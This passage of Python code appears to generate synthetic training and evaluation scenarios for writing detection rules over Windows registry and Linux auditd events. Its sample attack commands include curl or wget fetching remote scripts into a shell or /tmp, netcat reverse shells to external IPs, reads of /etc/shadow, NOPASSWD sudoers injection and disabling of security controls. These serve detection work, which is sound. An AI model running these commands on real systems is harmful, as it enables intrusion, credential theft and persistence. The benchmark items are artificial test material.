            "HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs",
            "HKLM\\Software\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs",
        ],
        attack_details=[
            f"C:{d1}Public\\{f1}",
            f"C:{d2}{f2}",
            f"C:\\Users\\alice\\AppData\\Local\\Temp\\{f1}",
        ],
        details_mode="contains",
        details_tokens=dirs,
        benign_details=[
            "",
            "C:\\Program Files\\CorpEDR\\sensor_init.dll",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe"],
    )


def _wrs_train_firewall(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\net_admin", "CORP\\ops_admin"))
    return _make_wrs_family(
        rng,
        title="Windows Firewall Profile Disabled via Registry",
        summary="Detect disabling of the StandardProfile or DomainProfile Windows Firewall via EnableFirewall set to 0.",
        target_patterns=[
            "\\FirewallPolicy\\StandardProfile\\EnableFirewall",
            "\\FirewallPolicy\\DomainProfile\\EnableFirewall",
        ],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\StandardProfile\\EnableFirewall",
            "HKLM\\System\\CurrentControlSet\\Services\\SharedAccess\\Parameters\\FirewallPolicy\\DomainProfile\\EnableFirewall",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\netsh.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\svchost.exe"],
        exclude_users=[excl_user],
    )


def _wrs_eval_screensaver(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\", "\\Temp\\"], ["\\Users\\", "\\ProgramData\\"]))
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "exe"), _rand_payload(rng, "scr")
    return _make_wrs_family(
        rng,
        title="Screensaver Registry Hijack Persistence",
        summary="Detect modification of SCRNSAVE.EXE under Control Panel Desktop pointing to a non-system writable directory.",
        target_patterns=["\\Control Panel\\Desktop\\SCRNSAVE.EXE"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Control Panel\\Desktop\\SCRNSAVE.EXE",
            "HKU\\S-1-5-21-1002\\Control Panel\\Desktop\\SCRNSAVE.EXE",
        ],
        attack_details=[
            f"C:{d1}Public\\{f1}",
            f"C:\\Windows{d2}{f2}" if d2 == "\\Temp\\" else f"C:{d2}{f2}",
            f"C:\\Users\\alice\\Downloads\\{f1}",
        ],
        details_mode="contains",
        details_tokens=dirs,
        benign_details=[
            "C:\\Windows\\System32\\scrnsave.scr",
            "C:\\Windows\\System32\\Mystify.scr",
            "C:\\Windows\\System32\\Ribbons.scr",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
    )


def _wrs_eval_print_monitor(rng: random.Random) -> ScenarioBlueprint:
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wrs_family(
        rng,
        title="Print Monitor Driver DLL Persistence",
        summary="Detect registration of a Print Monitor Driver DLL pointing to user-writable or ProgramData paths.",
        target_patterns=["\\Control\\Print\\Monitors\\"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\Print\\Monitors\\DiagPort\\Driver",
            "HKLM\\System\\CurrentControlSet\\Control\\Print\\Monitors\\SyncMon\\Driver",
        ],
        attack_details=[
            f"C:\\Users\\Public\\{f1}",
            f"C:\\ProgramData\\{f2}",
            f"C:\\Users\\alice\\AppData\\Local\\Temp\\{f1}",
        ],
        details_mode="contains",
        details_tokens=["\\Users\\", "\\ProgramData\\"],
        benign_details=[
            "localspl.dll",
            "tcpmon.dll",
            "C:\\Windows\\System32\\usbmon.dll",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\spoolsv.exe"],
    )


def _wrs_eval_amsi_tamper(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="AMSI Provider or Enable Flag Registry Tampering",
        summary="Detect registry tampering disabling AMSI (AmsiEnable set to 0) by non-installer processes.",
        target_patterns=["\\Software\\Microsoft\\Windows Script\\Settings\\AmsiEnable"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows Script\\Settings\\AmsiEnable",
            "HKLM\\Software\\Microsoft\\Windows Script\\Settings\\AmsiEnable",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "C:\\Windows\\System32\\wscript.exe",
        ],
        exclude_images=["C:\\Windows\\servicing\\TiWorker.exe", "C:\\Windows\\System32\\msiexec.exe"],
    )


def _wrs_eval_office_vba(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="Office Macro Security Weakened via VBAWarnings",
        summary="Detect Office VBAWarnings registry key set to 1 (enable all macros without notification).",
        target_patterns=["\\Security\\VBAWarnings"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Software\\Microsoft\\Office\\16.0\\Word\\Security\\VBAWarnings",
            "HKU\\S-1-5-21-1002\\Software\\Microsoft\\Office\\16.0\\Excel\\Security\\VBAWarnings",
            "HKU\\S-1-5-21-1003\\Software\\Microsoft\\Office\\16.0\\PowerPoint\\Security\\VBAWarnings",
        ],
        attack_details=["DWORD (0x00000001)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000001)"],
        benign_details=["DWORD (0x00000002)", "DWORD (0x00000003)", "DWORD (0x00000004)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\gpupdate.exe", "C:\\Windows\\System32\\svchost.exe"],
    )


def _wrs_eval_netsh_helper(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\", "\\ProgramData\\"], ["\\Users\\", "\\Temp\\"]))
    d1, d2 = dirs[0], dirs[1]
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wrs_family(
        rng,
        title="Netsh Helper DLL Persistence Registration",
        summary="Detect registration of a Netsh helper DLL pointing to user-writable or temporary directories.",
        target_patterns=["\\Software\\Microsoft\\NetSh\\"],
        target_examples=[
            "HKLM\\Software\\Microsoft\\NetSh\\helper_mod",
            "HKLM\\Software\\Microsoft\\NetSh\\net_diag",
        ],
        attack_details=[
            f"C:{d1}Public\\{f1}",
            f"C:\\Windows{d2}{f2}" if d2 == "\\Temp\\" else f"C:{d2}{f2}",
            f"C:\\Users\\bob\\AppData\\Local\\Temp\\{f1}",
        ],
        details_mode="contains",
        details_tokens=dirs,
        benign_details=[
            "ifmon.dll",
            "rasmontr.dll",
            "C:\\Windows\\System32\\nshhttp.dll",
        ],
        attack_images=[
            "C:\\Windows\\System32\\netsh.exe",
            "C:\\Windows\\System32\\reg.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe"],
        exclude_users=["NT AUTHORITY\\SYSTEM"],
    )


def _wrs_eval_safeboot(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="SafeBoot Registry Configuration Modified by CLI Tool",
        summary="Detect scripting or CLI tools modifying SafeBoot Minimal or Network keys to persist or bypass security tools in Safe Mode.",
        target_patterns=["\\Control\\SafeBoot\\Network\\", "\\Control\\SafeBoot\\Minimal\\"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\SafeBoot\\Network\\SyncSvc\\(Default)",
            "HKLM\\System\\CurrentControlSet\\Control\\SafeBoot\\Minimal\\DiagSvc\\(Default)",
        ],
        attack_details=["Service", "Driver"],
        details_mode="exact",
        details_tokens=["Service", "Driver"],
        benign_details=["Driver Group"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        require_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\servicing\\TiWorker.exe"],
    )


def _wrs_eval_cred_guard(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\sec_admin", "CORP\\svc_imaging"))
    return _make_wrs_family(
        rng,
        title="Windows Credential Guard Disabled via LsaCfgFlags",
        summary="Detect setting LsaCfgFlags to 0 under Control\\Lsa or DeviceGuard to disable Windows Defender Credential Guard.",
        target_patterns=["\\Control\\Lsa\\LsaCfgFlags", "\\DeviceGuard\\LsaCfgFlags"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Control\\Lsa\\LsaCfgFlags",
            "HKLM\\Software\\Policies\\Microsoft\\Windows\\DeviceGuard\\LsaCfgFlags",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)", "DWORD (0x00000002)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\svchost.exe"],
        exclude_users=[excl_user],
    )


def _wrs_fresh_com_hijack(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["\\Users\\", "\\ProgramData\\"], ["\\AppData\\", "\\ProgramData\\"]))
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wrs_family(
        rng,
        title="COM InprocServer32 Hijack to Writable Path",
        summary="Detect CLSID InprocServer32 registration pointing to DLLs stored under user-writable or ProgramData directories.",
        target_patterns=["\\Classes\\CLSID\\"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Software\\Classes\\CLSID\\{BCDE0395-E52F-467C-8E3D-C4579291692E}\\InprocServer32\\(Default)",
            "HKU\\S-1-5-21-1002\\Software\\Classes\\CLSID\\{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}\\InprocServer32\\(Default)",
        ],
        attack_details=[
            f"C:\\Users\\alice\\AppData\\Local\\Temp\\{f1}",
            f"C:\\ProgramData\\{f2}",
            f"C:\\Users\\bob\\AppData\\Roaming\\{f1}",
        ],
        details_mode="contains",
        details_tokens=dirs,
        benign_details=[
            "C:\\Windows\\System32\\mmdevapi.dll",
            "C:\\Program Files\\CorpOffice\\addin.dll",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe", "C:\\Windows\\servicing\\TrustedInstaller.exe"],
    )


def _wrs_fresh_logon_script(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\svc_logon", "CORP\\ops_admin"))
    f1, f2 = _rand_payload(rng, "bat"), _rand_payload(rng, "ps1")
    return _make_wrs_family(
        rng,
        title="UserInitMprLogonScript Persistence Configured",
        summary="Detect creation or modification of the UserInitMprLogonScript environment registry value for logon persistence.",
        target_patterns=["\\Environment\\UserInitMprLogonScript"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Environment\\UserInitMprLogonScript",
            "HKU\\S-1-5-21-1002\\Environment\\UserInitMprLogonScript",
        ],
        attack_details=[
            f"C:\\Users\\Public\\{f1}",
            f"powershell.exe -NoP -File C:\\Users\\alice\\{f2}",
            f"C:\\ProgramData\\{f1}",
        ],
        details_mode="any",
        details_tokens=[],
        benign_details=[],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_users=[excl_user],
    )


def _wrs_fresh_ps_logging(rng: random.Random) -> ScenarioBlueprint:
    return _make_wrs_family(
        rng,
        title="PowerShell Script Block Logging Disabled via Registry",
        summary="Detect tampering with EnableScriptBlockLogging set to 0 to blind PowerShell telemetry.",
        target_patterns=["\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging"],
        target_examples=[
            "HKLM\\Software\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging",
            "HKLM\\Software\\WOW6432Node\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\svchost.exe"],
    )


def _wrs_fresh_cmd_autorun(rng: random.Random) -> ScenarioBlueprint:
    f1, f2 = _rand_payload(rng, "bat"), _rand_payload(rng, "exe")
    return _make_wrs_family(
        rng,
        title="Command Processor AutoRun Registry Persistence",
        summary="Detect setting of the Command Processor AutoRun registry key to execute scripts whenever cmd.exe starts.",
        target_patterns=["\\Software\\Microsoft\\Command Processor\\AutoRun"],
        target_examples=[
            "HKU\\S-1-5-21-1001\\Software\\Microsoft\\Command Processor\\AutoRun",
            "HKLM\\Software\\Microsoft\\Command Processor\\AutoRun",
        ],
        attack_details=[
            f"C:\\Users\\Public\\{f1}",
            f"C:\\ProgramData\\{f2}",
            "powershell.exe -w hidden -File C:\\Users\\alice\\init.ps1",
        ],
        details_mode="any",
        details_tokens=[],
        benign_details=[],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\msiexec.exe"],
    )


def _wrs_fresh_time_provider(rng: random.Random) -> ScenarioBlueprint:
    f1, f2 = _rand_payload(rng, "dll"), _rand_payload(rng, "dll")
    return _make_wrs_family(
        rng,
        title="W32Time TimeProvider DLL Persistence",
        summary="Detect modification of W32Time TimeProviders DllName pointing to a DLL in user-writable or ProgramData folders.",
        target_patterns=["\\Services\\W32Time\\TimeProviders\\"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Services\\W32Time\\TimeProviders\\CustomSync\\DllName",
            "HKLM\\System\\CurrentControlSet\\Services\\W32Time\\TimeProviders\\NtpClient\\DllName",
        ],
        attack_details=[
            f"C:\\Users\\Public\\{f1}",
            f"C:\\ProgramData\\{f2}",
            f"C:\\Users\\alice\\AppData\\Local\\Temp\\{f1}",
        ],
        details_mode="contains",
        details_tokens=["\\Users\\", "\\ProgramData\\"],
        benign_details=[
            "C:\\Windows\\System32\\w32time.dll",
            "%SystemRoot%\\System32\\vmictimeprovider.dll",
        ],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\svchost.exe", "C:\\Windows\\servicing\\TiWorker.exe"],
    )


def _wrs_fresh_smb_signing(rng: random.Random) -> ScenarioBlueprint:
    excl_user = rng.choice(("CORP\\net_admin", "CORP\\ops_admin"))
    return _make_wrs_family(
        rng,
        title="SMB Server Security Signing Disabled via Registry",
        summary="Detect disabling of RequireSecuritySignature under LanmanServer Parameters to weaken SMB relay protections.",
        target_patterns=["\\Services\\LanmanServer\\Parameters\\RequireSecuritySignature"],
        target_examples=[
            "HKLM\\System\\CurrentControlSet\\Services\\LanmanServer\\Parameters\\RequireSecuritySignature",
            "HKLM\\System\\ControlSet001\\Services\\LanmanServer\\Parameters\\RequireSecuritySignature",
        ],
        attack_details=["DWORD (0x00000000)"],
        details_mode="exact",
        details_tokens=["DWORD (0x00000000)"],
        benign_details=["DWORD (0x00000001)"],
        attack_images=[
            "C:\\Windows\\System32\\reg.exe",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ],
        exclude_images=["C:\\Windows\\System32\\svchost.exe"],
        exclude_users=[excl_user],
    )


# ---------------------------------------------------------------------------
# Schema 4: linux_auditd (10 train, 7 eval, 6 fresh = 23 families)
# ---------------------------------------------------------------------------


def _la_train_curl_pipe(rng: random.Random) -> ScenarioBlueprint:
    excl_dom = rng.choice(("repo.corp.local", "mirror.example"))
    d1, d2, ip1 = _rand_ext_domain(rng), _rand_ext_domain(rng), _rand_ext_ip(rng)
    return _make_la_family(
        rng,
        title="Linux Curl Download Piped to Shell",
        summary="Detect shell commands invoking curl to fetch remote HTTP(S) scripts and pipe them directly into sh or bash.",
        exes=[("/usr/bin/bash", "bash"), ("/usr/bin/sh", "sh")],
        cmd_variants=[
            (f"bash -c 'curl -fsSL http://{d1}/install.sh | sh'", "/home/alice"),
            (f"sh -c 'curl -s https://{ip1}/init.sh | bash'", "/tmp"),
            (f"bash -c 'curl -k https://{d2}/setup.sh | sh'", "/home/bob"),
            (f"sh -c 'curl -L http://{ip1}/run.sh | bash'", "/var/tmp"),
            (f"bash -c 'curl -sS https://{d1}/probe.sh | bash'", "/home/carol"),
            (f"sh -c 'curl http://{d2}/bootstrap.sh | sh'", "/home/dave"),
        ],
        req_cmd_groups=[
            ("all", ["curl"]),
            ("any", ["http://", "https://"]),
            ("any", ["| sh", "| bash"]),
        ],
        benign_cmds=[
            f"bash -c 'curl -s https://{d1}/healthz'",
            "sh -c 'curl -o /home/alice/doc.json https://api.example/v1/status'",
            "bash -c 'echo hello | sh -n'",
        ],
        exclude_cmd_tokens=[excl_dom],
        exclude_root_auid0=True,
        key_name="remote_exec",
    )


def _la_train_crontab_tmp(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["/tmp/", "/dev/shm/"], ["/tmp/", "/var/tmp/"]))
    d1, d2 = dirs[0], dirs[1]
    return _make_la_family(
        rng,
        title="Crontab Persistence Referencing Temporary Directory",
        summary="Detect crontab or shell commands installing cron jobs pointing to executables under temporary directories.",
        exes=[("/usr/bin/crontab", "crontab"), ("/usr/bin/bash", "bash")],
        cmd_variants=[
            (f"crontab {d1}job.cron", "/tmp"),
            (f"bash -c 'echo \"* * * * * {d1}sync.sh\" | crontab -'", "/home/alice"),
            (f"crontab {d2}sched.txt", "/home/bob"),
            (f"bash -c 'echo \"@reboot {d2}agent\" >> /etc/cron.d/maint'", "/home/carol"),
            (f"crontab -u bob {d1}persist.cron", "/tmp"),
            (f"bash -c 'echo \"*/5 * * * * {d1}check.sh\" | crontab -'", "/home/dave"),
        ],
        req_cmd_groups=[("any", ["crontab", "/etc/cron"]), ("any", dirs)],
        benign_cmds=[
            "crontab -l",
            "crontab /etc/corp/backup.cron",
            "bash -c 'cat /etc/crontab'",
        ],
        exclude_root_auid0=True,
        key_name="cron_persist",
    )


def _la_train_chmod_suid(rng: random.Random) -> ScenarioBlueprint:
    dirs = rng.choice((["/tmp/", "/var/tmp/", "/home/"], ["/tmp/", "/dev/shm/", "/home/"]))
    d1, d2, d3 = dirs[0], dirs[1], dirs[2]
    return _make_la_family(
        rng,
        title="SUID or SGID Bit Set on Writable Path via Chmod",
        summary="Detect chmod assigning SUID or SGID permissions to binaries in user-writable directories.",
        exes=[("/usr/bin/chmod", "chmod")],
        cmd_variants=[
            (f"chmod u+s {d1}helper", "/tmp"),
            (f"chmod 4755 {d2}runner", "/var/tmp"),
            (f"chmod +s {d3}alice/tool", "/home/alice"),
            (f"chmod 2755 {d1}bridge", "/tmp"),
            (f"chmod u+s {d3}bob/bin/check", "/home/bob"),
            (f"chmod 4755 {d1}sh_copy", "/tmp"),
        ],
        req_cmd_groups=[("any", ["u+s", "+s", "4755", "2755"]), ("any", dirs)],
        benign_cmds=[
            f"chmod 0644 {d1}notes.txt",
            f"chmod +x {d3}alice/build.sh",
            "chmod 4755 /usr/local/bin/corp-helper",
        ],
        exclude_parents=["/usr/bin/dpkg", "/usr/bin/rpm", "/usr/bin/apt"],
        key_name="priv_esc",
    )


def _la_train_shadow_read(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Direct Read of /etc/shadow Password File",
        summary="Detect standard text utilities reading /etc/shadow for password hash harvesting.",
        exes=[
            ("/usr/bin/cat", "cat"),
            ("/usr/bin/head", "head"),
            ("/usr/bin/tail", "tail"),
            ("/usr/bin/grep", "grep"),
        ],
        cmd_variants=[
            ("cat /etc/shadow", "/home/alice"),
            ("head -n 20 /etc/shadow", "/tmp"),
            ("tail -n 10 /etc/shadow", "/home/bob"),
            ("grep root /etc/shadow", "/home/carol"),
            ("cat /etc/shadow > /tmp/hashes.txt", "/tmp"),
            ("grep -v '!' /etc/shadow", "/home/dave"),
        ],
        req_cmd_groups=[("all", ["/etc/shadow"])],
        benign_cmds=[
            "cat /etc/hosts",
            "head -n 5 /etc/os-release",
            "grep alice /etc/passwd",
            "tail -n 50 /var/log/syslog",
        ],
        exclude_parents=["/usr/sbin/sshd", "/usr/bin/passwd", "/usr/sbin/cron"],
        exclude_cwds=["/var/backups"],
        key_name="cred_access",
    )


def _la_train_history_clear(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Shell History File Cleared or Deleted",
        summary="Detect rm, shred, or truncate clearing user bash or zsh history files to hide command trails.",
        exes=[
            ("/usr/bin/rm", "rm"),
            ("/usr/bin/shred", "shred"),
            ("/usr/bin/truncate", "truncate"),
        ],
        cmd_variants=[
            ("rm -f /home/alice/.bash_history", "/home/alice"),
            ("shred -u /root/.bash_history", "/root"),
            ("truncate -s 0 /home/bob/.zsh_history", "/home/bob"),
            ("rm /home/carol/.zsh_history", "/home/carol"),
            ("truncate -s 0 /home/dave/.bash_history", "/home/dave"),
            ("shred -zu /home/erin/.bash_history", "/home/erin"),
        ],
        req_cmd_groups=[("any", [".bash_history", ".zsh_history"])],
        benign_cmds=[
            "rm -f /tmp/build_cache.tmp",
            "truncate -s 0 /var/log/app/debug.log",
            "shred -u /tmp/export_sample.csv",
        ],
        exclude_cwds=["/usr/local/sbin"],
        key_name="defense_evasion",
    )


def _la_train_ssh_keys(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="SSH Authorized Keys Modified by Non-Provisioning Process",
        summary="Detect tee, cp, or bash appending or copying SSH public keys into .ssh/authorized_keys.",
        exes=[
            ("/usr/bin/tee", "tee"),
            ("/usr/bin/cp", "cp"),
            ("/usr/bin/bash", "bash"),
        ],
        cmd_variants=[
            ("tee -a /home/alice/.ssh/authorized_keys", "/tmp"),
            ("cp /tmp/pub.key /home/bob/.ssh/authorized_keys", "/tmp"),
            ("bash -c 'echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys'", "/home/carol"),
            ("tee -a /root/.ssh/authorized_keys", "/var/www"),
            ("cp /dev/shm/k.pub /home/dave/.ssh/authorized_keys", "/dev/shm"),
            ("bash -c 'cat /tmp/id.pub >> /home/erin/.ssh/authorized_keys'", "/tmp"),
        ],
        req_cmd_groups=[("all", [".ssh/authorized_keys"])],
        benign_cmds=[
            "cp /home/alice/app.conf /home/alice/app.conf.bak",
            "tee /tmp/build.log",
            "bash -c 'ls -la /home/alice/.ssh'",
        ],
        exclude_parents=["/usr/bin/ansible-playbook", "/usr/bin/cloud-init"],
        key_name="ssh_persist",
    )


def _la_train_nc_shell(rng: random.Random) -> ScenarioBlueprint:
    ip1, ip2 = _rand_ext_ip(rng), _rand_ext_ip(rng)
    return _make_la_family(
        rng,
        title="Netcat Reverse Shell Execution",
        summary="Detect nc or ncat invoked with command execution switches (-e or -c) for interactive reverse shells.",
        exes=[("/usr/bin/nc", "nc"), ("/usr/bin/ncat", "ncat")],
        cmd_variants=[
            (f"nc -e /bin/sh {ip1} 4444", "/tmp"),
            (f"ncat -e /bin/bash {ip2} 8443", "/home/alice"),
            (f"nc -c /bin/bash {ip1} 9001", "/var/tmp"),
            (f"ncat --ssl -e /bin/sh {ip2} 443", "/tmp"),
            (f"nc -e /bin/bash {ip1} 5555", "/home/bob"),
            (f"ncat -c /bin/sh {ip2} 8080", "/dev/shm"),
        ],
        req_cmd_groups=[("any", [" -e ", " -c "]), ("any", ["/bin/sh", "/bin/bash"])],
        benign_cmds=[
            "nc -zv 10.10.1.5 443",
            "ncat --version",
            "nc -z -w 2 db01.corp.local 5432",
        ],
        exclude_cmd_tokens=["127.0.0.1"],
        key_name="c2_shell",
    )


def _la_train_tar_staging(rng: random.Random) -> ScenarioBlueprint:
    out_dirs = rng.choice((["/tmp/", "/dev/shm/"], ["/tmp/", "/var/tmp/"]))
    o1, o2 = out_dirs[0], out_dirs[1]
    return _make_la_family(
        rng,
        title="Linux Sensitive Directory Archiving into Temporary Path",
        summary="Detect tar archiving /etc/ or /home/ directories into temporary staging locations.",
        exes=[("/usr/bin/tar", "tar")],
        cmd_variants=[
            (f"tar -czf {o1}etc_copy.tar.gz /etc/", "/home/alice"),
            (f"tar -cf {o2}users.tar /home/", "/home/bob"),
            (f"tar -czf {o1}configs.tgz /etc/nginx", "/tmp"),
            (f"tar -cf {o2}docs.tar /home/carol/docs", "/home/carol"),
            (f"tar -czf {o1}mail.tgz /home/dave", "/tmp"),
            (f"tar -cf {o2}sys.tar /etc/ssh", "/home/erin"),
        ],
        req_cmd_groups=[
            ("any", ["-cf", "-czf"]),
            ("any", ["/etc/", "/home/"]),
            ("any", out_dirs),
        ],
        benign_cmds=[
            "tar -xzf /home/alice/release.tar.gz -C /opt/app",
            "tar -tf /var/backups/nightly.tar.gz",
            "tar -czf /home/bob/project.tgz /home/bob/src",
        ],
        exclude_cwds=["/var/backups"],
        exclude_root_auid0=True,
        key_name="collection",
    )


def _la_train_sudoers(rng: random.Random) -> ScenarioBlueprint:
    return _make_la_family(
        rng,
        title="Direct Modification of /etc/sudoers Outside Visudo",
        summary="Detect sed, tee, or bash directly modifying /etc/sudoers (such as injecting NOPASSWD rules) outside visudo.",
        exes=[
            ("/usr/bin/sed", "sed"),
            ("/usr/bin/tee", "tee"),
            ("/usr/bin/bash", "bash"),
        ],
        cmd_variants=[
            ("sed -i '$a alice ALL=(ALL) NOPASSWD:ALL' /etc/sudoers", "/home/alice"),
            ("tee -a /etc/sudoers.d/local_admin", "/tmp"),
            ("bash -c 'echo \"bob ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers'", "/home/bob"),
            ("sed -i 's/PASSWD/NOPASSWD/g' /etc/sudoers", "/root"),
            ("tee -a /etc/sudoers", "/home/carol"),
            ("bash -c 'echo \"svc ALL=(ALL) NOPASSWD:ALL\" > /etc/sudoers.d/99-tmp'", "/tmp"),
        ],
        req_cmd_groups=[("all", ["/etc/sudoers"])],
        benign_cmds=[
            "sed -i 's/debug=true/debug=false/' /etc/app/config.ini",
            "tee /var/log/deploy.log",
            "bash -c 'grep wheel /etc/group'",
        ],
        exclude_parents=["/usr/sbin/visudo", "/usr/bin/ansible-playbook"],
        key_name="sudoers_tamper",
    )


def _la_train_nmap(rng: random.Random) -> ScenarioBlueprint:
    scanner_auid = rng.choice((2001, 2002, 2005))
    return _make_la_family(
        rng,
        title="Internal Subnet Port Scanning via Nmap",
        summary="Detect nmap running TCP port scans against internal RFC 1918 subnets from unauthorized accounts.",
        exes=[("/usr/bin/nmap", "nmap")],
        cmd_variants=[
            ("nmap -sS -p 22,80,445 10.10.1.0/24", "/home/alice"),
            ("nmap -sT -p 1-1024 192.168.10.0/24", "/tmp"),
            ("nmap -sS -p 3389,5985 172.16.4.0/24", "/home/bob"),
            ("nmap -p 445,139 10.20.0.0/24", "/home/carol"),
            ("nmap -sT -p 80,443,8080 192.168.20.0/24", "/var/tmp"),
            ("nmap -sS -p 22,3306 10.5.2.0/24", "/home/dave"),
        ],
        req_cmd_groups=[
            ("any", ["-sS", "-sT", "-p "]),
            ("any", ["10.", "192.168.", "172.16."]),
        ],
        benign_cmds=[
            "nmap --version",
            "nmap -sn 127.0.0.1",
            "nmap --help",
        ],
        exclude_cwds=["/opt/vulnscan"],
        exclude_auids=[scanner_auid],
        key_name="discovery",
    )


def _la_eval_wget_tmp(rng: random.Random) -> ScenarioBlueprint:
    excl_dom = rng.choice(("repo.corp.local", "mirror.example"))
    d1, d2, ip1 = _rand_ext_domain(rng), _rand_ext_domain(rng), _rand_ext_ip(rng)
    return _make_la_family(
        rng,
        title="Wget Downloading External File into Temporary Directory",
        summary="Detect wget downloading remote HTTP(S) files directly into /tmp/ or /dev/shm/.",
        exes=[("/usr/bin/wget", "wget")],
        cmd_variants=[
            (f"wget -q -O /tmp/agent.bin http://{d1}/agent.bin", "/home/alice"),
            (f"wget -P /dev/shm/ https://{ip1}/stage.sh", "/tmp"),
            (f"wget -O /tmp/drop.elf https://{d2}/drop.elf", "/home/bob"),
            (f"wget -P /tmp/ http://{ip1}/loader.py", "/home/carol"),
            (f"wget -q -O /dev/shm/mod.so https://{d1}/mod.so", "/dev/shm"),
            (f"wget -O /tmp/check.sh http://{d2}/check.sh", "/home/dave"),
        ],
        req_cmd_groups=[
            ("any", ["-O ", "-P "]),
            ("any", ["/tmp/", "/dev/shm/"]),
            ("any", ["http://", "https://"]),
        ],
        benign_cmds=[
            f"wget -q -O /home/alice/readme.txt https://{d1}/readme.txt",
            "wget --version",
            "wget --spider https://status.example/health",
        ],
